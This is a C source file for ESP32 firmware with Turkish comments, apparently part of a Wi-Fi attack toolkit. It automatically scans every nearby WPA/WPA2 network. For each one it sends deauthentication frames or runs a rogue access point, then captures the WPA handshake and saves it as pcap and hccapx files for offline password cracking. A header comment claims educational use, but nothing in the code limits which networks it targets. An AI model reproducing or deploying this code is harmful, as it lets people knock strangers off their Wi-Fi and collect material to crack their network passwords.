/**
 * @file auto_attack.c
 * @brief Otomatik multi-target handshake capture implementasyonu
 * 
 * Sadece eğitim ve kendi ağ testi amaçlı kullanılmalıdır.
 */

#include "auto_attack.h"
#include "attack.h"
#include "attack_handshake.h"
#include "attack_method.h"
#include "wifi_controller.h"
#include "frame_analyzer.h"
#include "frame_analyzer_types.h"
#include "pcap_serializer.h"
#include "hccapx_serializer.h"
#include "storage_manager.h"

#define LOG_LOCAL_LEVEL ESP_LOG_VERBOSE
#include "esp_log.h"
#include "esp_err.h"
#include "esp_event.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>
#include <stdio.h>

static const char* TAG = "auto_attack";
static auto_attack_session_t session;
static esp_timer_handle_t attack_timer_handle;
static TaskHandle_t auto_attack_task_handle = NULL;
static bool attack_in_progress = false;
static volatile bool eapol_captured = false;
static volatile uint16_t eapol_frame_count = 0;

// Forward declarations
static void auto_attack_task(void* pvParameters);
static void attack_timeout_handler(void* arg);
static bool perform_handshake_attack(uint16_t target_index, uint8_t method, uint8_t timeout_s);
static void update_target_status(uint16_t index, handshake_status_t status);

/**
 * @brief EAPOL key frame event handler for auto attack
 * Processes captured EAPOL-Key frames and serializes them
 */
static void auto_eapolkey_handler(void *args, esp_event_base_t event_base, int32_t event_id, void *event_data) {
    wifi_promiscuous_pkt_t *frame = (wifi_promiscuous_pkt_t *) event_data;
    eapol_frame_count++;
    ESP_LOGI(TAG, "Got EAPoL-Key frame #%d", eapol_frame_count);
    attack_append_status_content(frame->payload, frame->rx_ctrl.sig_len);
    pcap_serializer_append_frame(frame->payload, frame->rx_ctrl.sig_len, frame->rx_ctrl.timestamp);
    hccapx_serializer_add_frame((data_frame_t *) frame->payload);
    if (eapol_frame_count >= 2) {
        eapol_captured = true;
    }
}

void auto_attack_init(void) {
    ESP_LOGI(TAG, "Initializing auto attack module...");
    memset(&session, 0, sizeof(session));
    session.state = AUTO_ATTACK_IDLE;
    
    const esp_timer_create_args_t timer_args = {
        .callback = &attack_timeout_handler,
        .name = "attack_timeout"
    };
    ESP_ERROR_CHECK(esp_timer_create(&timer_args, &attack_timer_handle));
    
    // Initialize storage
    storage_manager_init();
    
    ESP_LOGI(TAG, "Auto attack module initialized");
}

uint16_t auto_attack_scan_targets(void) {
    ESP_LOGI(TAG, "Scanning for target APs...");
    session.state = AUTO_ATTACK_SCANNING;
    
    // Scan for nearby APs
    wifictl_scan_nearby_aps();
    const wifictl_ap_records_t* ap_records = wifictl_get_ap_records();
    
    session.target_count = 0;
    
    for (uint16_t i = 0; i < ap_records->count && i < MAX_TARGETS; i++) {
        const wifi_ap_record_t* ap = &ap_records->records[i];
        
        // Sadece WPA/WPA2 ağları hedef al (WEP ve açık ağlar hariç)
        if (ap->authmode == WIFI_AUTH_OPEN || 
            ap->authmode == WIFI_AUTH_WEP) {
            ESP_LOGD(TAG, "Skipping open/WEP network: %s", ap->ssid);
            continue;
        }
        
        target_ap_t* target = &session.targets[session.target_count];
        strncpy(target->ssid, (char*)ap->ssid, MAX_SSID_LEN - 1);
        target->ssid[MAX_SSID_LEN - 1] = '\0';
        memcpy(target->bssid, ap->bssid, 6);
        target->channel = ap->primary;
        target->rssi = ap->rssi;
        target->status = HANDSHAKE_STATUS_PENDING;
        target->timestamp = 0;
        
        char temp_ssid[33];
        strncpy(temp_ssid, target->ssid, 32);
        temp_ssid[32] = '\0';
        
        snprintf(target->capture_file, sizeof(target->capture_file), 
                 "/%s_%02X%02X%02X.hccapx", 
                 temp_ssid,
                 target->bssid[3], target->bssid[4], target->bssid[5]);
        
        ESP_LOGI(TAG, "Found target [%d]: %s (Ch:%d, RSSI:%d)", 
                 session.target_count, target->ssid, target->channel, target->rssi);
        
        session.target_count++;
    }
    
    session.state = AUTO_ATTACK_IDLE;
    ESP_LOGI(TAG, "Scan complete. Found %d valid targets", session.target_count);
    
    return session.target_count;
}

bool auto_attack_start(uint8_t method, uint8_t timeout_s) {
    if (session.target_count == 0) {
        ESP_LOGE(TAG, "No targets found. Run scan first!");
        return false;
    }
    
    if (attack_in_progress) {
        ESP_LOGW(TAG, "Auto attack already in progress!");
        return false;
    }
    
    ESP_LOGI(TAG, "Starting auto attack on %d targets...", session.target_count);
    
    session.current_index = 0;
    session.success_count = 0;
    session.failed_count = 0;
    session.start_time = esp_timer_get_time() / 1000000;
    session.state = AUTO_ATTACK_ATTACKING;
    attack_in_progress = true;
    
    // Create auto attack task
    xTaskCreate(auto_attack_task, "auto_attack_task", 8192, 
                (void*)(uintptr_t)((method << 8) | timeout_s), 
                5, &auto_attack_task_handle);
    
    return true;
}

static void single_attack_task(void* pvParameters) {
    uint32_t params = (uint32_t)(uintptr_t)pvParameters;
    uint16_t target_index = (params >> 16) & 0xFFFF;
    uint8_t method = (params >> 8) & 0xFF;
    uint8_t timeout_s = params & 0xFF;

    target_ap_t* target = &session.targets[target_index];
    ESP_LOGI(TAG, "[Single] Attacking: %s (Ch:%d)", target->ssid, target->channel);

    bool success = perform_handshake_attack(target_index, method, timeout_s);

    if (success) {
        session.success_count++;
        ESP_LOGI(TAG, "[Single] Handshake captured for: %s", target->ssid);
        if (storage_manager_save_handshake(target->ssid, target->bssid)) {
            ESP_LOGI(TAG, "[Single] Handshake saved for: %s", target->ssid);
        }
    } else {
        session.failed_count++;
        ESP_LOGW(TAG, "[Single] Failed to capture handshake for: %s", target->ssid);
    }

    session.state = AUTO_ATTACK_COMPLETE;
    session.end_time = esp_timer_get_time() / 1000000;
    attack_in_progress = false;
    auto_attack_task_handle = NULL;
    vTaskDelete(NULL);
}

bool auto_attack_single(uint16_t target_index, uint8_t method, uint8_t timeout_s) {
    if (target_index >= session.target_count) {
        ESP_LOGE(TAG, "Invalid target index: %d (max: %d)", target_index, session.target_count);
        return false;
    }
    if (attack_in_progress) {
        ESP_LOGW(TAG, "Attack already in progress!");
        return false;
    }

    ESP_LOGI(TAG, "Starting single target attack on: %s",
             session.targets[target_index].ssid);

    session.current_index = target_index;
    session.success_count = 0;
    session.failed_count = 0;
    session.start_time = esp_timer_get_time() / 1000000;
    session.state = AUTO_ATTACK_ATTACKING;
    attack_in_progress = true;

    uint32_t params = ((uint32_t)target_index << 16) | ((uint32_t)method << 8) | timeout_s;
    xTaskCreate(single_attack_task, "single_attack", 8192,
                (void*)(uintptr_t)params, 5, &auto_attack_task_handle);

    return true;
}

void auto_attack_stop(void) {
    ESP_LOGI(TAG, "Stopping auto attack...");
    
    attack_in_progress = false;
    
    if (auto_attack_task_handle != NULL) {
        vTaskDelete(auto_attack_task_handle);
        auto_attack_task_handle = NULL;
    }
    
    esp_timer_stop(attack_timer_handle);
    
    // Stop any ongoing attack
    attack_handshake_stop();
    
    session.state = AUTO_ATTACK_COMPLETE;
    session.end_time = esp_timer_get_time() / 1000000;
    
    ESP_LOGI(TAG, "Auto attack stopped. Success: %d, Failed: %d", 
             session.success_count, session.failed_count);
}

static void auto_attack_task(void* pvParameters) {
    uint32_t params = (uint32_t)(uintptr_t)pvParameters;
    uint8_t method = (params >> 8) & 0xFF;
    uint8_t timeout_s = params & 0xFF;
    
    ESP_LOGI(TAG, "Auto attack task started. Method: %d, Timeout: %ds", method, timeout_s);
    
    for (session.current_index = 0; 
         session.current_index < session.target_count && attack_in_progress; 
         session.current_index++) {
        
        target_ap_t* target = &session.targets[session.current_index];
        
        ESP_LOGI(TAG, "[%d/%d] Attacking: %s", 
                 session.current_index + 1, session.target_count, target->ssid);
        
        bool success = perform_handshake_attack(session.current_index, method, timeout_s);
        
        if (success) {
            session.success_count++;
            ESP_LOGI(TAG, "Successfully captured handshake for: %s", target->ssid);
            
            // Save the captured handshake
            if (storage_manager_save_handshake(target->ssid, target->bssid)) {
                ESP_LOGI(TAG, "Handshake saved for: %s", target->ssid);
            }
        } else {
            session.failed_count++;
            ESP_LOGW(TAG, "Failed to capture handshake for: %s", target->ssid);
        }
        
        // Delay between attacks
        if (attack_in_progress && session.current_index < session.target_count - 1) {
            ESP_LOGD(TAG, "Waiting %d ms before next attack...", DELAY_BETWEEN_ATTACKS_MS);
            vTaskDelay(pdMS_TO_TICKS(DELAY_BETWEEN_ATTACKS_MS));
        }
    }
    
    session.state = AUTO_ATTACK_COMPLETE;
    session.end_time = esp_timer_get_time() / 1000000;
    attack_in_progress = false;
    
    ESP_LOGI(TAG, "Auto attack complete! Duration: %lu seconds", 
             session.end_time - session.start_time);
    ESP_LOGI(TAG, "Results - Success: %d, Failed: %d", 
             session.success_count, session.failed_count);
    
    auto_attack_task_handle = NULL;
    vTaskDelete(NULL);
}

static bool perform_handshake_attack(uint16_t target_index, uint8_t method, uint8_t timeout_s) {
    target_ap_t* target = &session.targets[target_index];

    // Get AP record
    const wifi_ap_record_t* ap_record = NULL;
    const wifictl_ap_records_t* ap_records = wifictl_get_ap_records();

    for (uint16_t i = 0; i < ap_records->count; i++) {
        if (memcmp(ap_records->records[i].bssid, target->bssid, 6) == 0) {
            ap_record = &ap_records->records[i];
            break;
        }
    }

    if (ap_record == NULL) {
        ESP_LOGE(TAG, "AP record not found for: %s", target->ssid);
        update_target_status(target_index, HANDSHAKE_STATUS_FAILED);
        return false;
    }

    update_target_status(target_index, HANDSHAKE_STATUS_CAPTURING);

    // Reset EAPOL capture state
    eapol_captured = false;
    eapol_frame_count = 0;

    // Reset attack status content for this target
    attack_update_status(RUNNING);

    // Initialize serializers
    pcap_serializer_init();
    hccapx_serializer_init((uint8_t*)target->ssid, strlen(target->ssid));

    // Start sniffer - filter data frames only
    wifictl_sniffer_filter_frame_types(true, false, false);
    wifictl_sniffer_start(target->channel);

    // Start frame analyzer for this target's BSSID
    frame_analyzer_capture_start(SEARCH_HANDSHAKE, target->bssid);

    // Register EAPOL event handler - THIS WAS MISSING!
    ESP_ERROR_CHECK(esp_event_handler_register(FRAME_ANALYZER_EVENTS, DATA_FRAME_EVENT_EAPOLKEY_FRAME, &auto_eapolkey_handler, NULL));
    ESP_LOGI(TAG, "EAPOL handler registered, listening on channel %d...", target->channel);

    // Start deauth attack based on method
    switch (method) {
        case 0: // Broadcast
            ESP_LOGI(TAG, "Sending broadcast deauth frames...");
            attack_method_broadcast(ap_record, 5);
            break;
        case 1: // Rogue AP
            ESP_LOGI(TAG, "Starting rogue AP method...");
            attack_method_rogueap(ap_record);
            break;
        case 2: // Passive
        default:
            ESP_LOGI(TAG, "Passive listen mode...");
            break;
    }

    // Wait for handshake capture or timeout
    bool handshake_captured = false;
    int64_t start_time = esp_timer_get_time();
    int64_t timeout_us = (int64_t)timeout_s * 1000000;

    while ((esp_timer_get_time() - start_time) < timeout_us && attack_in_progress) {
        // Check if we captured at least 2 EAPOL frames (4-way handshake needs 2+)
        if (eapol_captured) {
            ESP_LOGI(TAG, "Handshake captured! (%d EAPOL frames)", eapol_frame_count);
            handshake_captured = true;
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(200));
    }

    if (!handshake_captured && eapol_frame_count > 0) {
        ESP_LOGW(TAG, "Partial capture: %d EAPOL frames (need 2+)", eapol_frame_count);
    }

    // Stop attack methods
    switch (method) {
        case 0:
            attack_method_broadcast_stop();
            break;
        case 1:
            wifictl_mgmt_ap_start();
            wifictl_restore_ap_mac();
            break;
    }

    // Stop sniffer and analyzer
    wifictl_sniffer_stop();
    frame_analyzer_capture_stop();

    // Unregister EAPOL handler
    esp_event_handler_unregister(FRAME_ANALYZER_EVENTS, DATA_FRAME_EVENT_EAPOLKEY_FRAME, &auto_eapolkey_handler);

    // Update status
    if (handshake_captured) {
        update_target_status(target_index, HANDSHAKE_STATUS_SUCCESS);
    } else {
        update_target_status(target_index, HANDSHAKE_STATUS_TIMEOUT);
    }

    return handshake_captured;
}

static void attack_timeout_handler(void* arg) {
    ESP_LOGD(TAG, "Attack timeout triggered");
    // Timeout handled in perform_handshake_attack loop
}

static void update_target_status(uint16_t index, handshake_status_t status) {
    if (index < MAX_TARGETS) {
        session.targets[index].status = status;
        session.targets[index].timestamp = esp_timer_get_time() / 1000000;
    }
}

auto_attack_state_t auto_attack_get_state(void) {
    return session.state;
}

const auto_attack_session_t* auto_attack_get_session(void) {
    return &session;
}

const target_ap_t* auto_attack_get_target(uint16_t index) {
    if (index < session.target_count) {
        return &session.targets[index];
    }
    return NULL;
}

uint16_t auto_attack_save_results(void) {
    ESP_LOGI(TAG, "Saving all captured handshakes...");
    
    uint16_t saved_count = 0;
    for (uint16_t i = 0; i < session.target_count; i++) {
        if (session.targets[i].status == HANDSHAKE_STATUS_SUCCESS) {
            if (storage_manager_save_handshake(session.targets[i].ssid, 
                                               session.targets[i].bssid)) {
                saved_count++;
            }
        }
    }
    
    ESP_LOGI(TAG, "Saved %d handshakes", saved_count);
    return saved_count;
}

void auto_attack_clear_results(void) {
    ESP_LOGI(TAG, "Clearing all results...");
    
    for (uint16_t i = 0; i < session.target_count; i++) {
        session.targets[i].status = HANDSHAKE_STATUS_PENDING;
        session.targets[i].timestamp = 0;
    }
    
    session.success_count = 0;
    session.failed_count = 0;
    session.current_index = 0;
    
    storage_manager_clear_all();
    
    ESP_LOGI(TAG, "Results cleared");
}

uint8_t auto_attack_get_progress(void) {
    if (session.target_count == 0) {
        return 0;
    }
    
    return (uint8_t)((session.current_index * 100) / session.target_count);
}
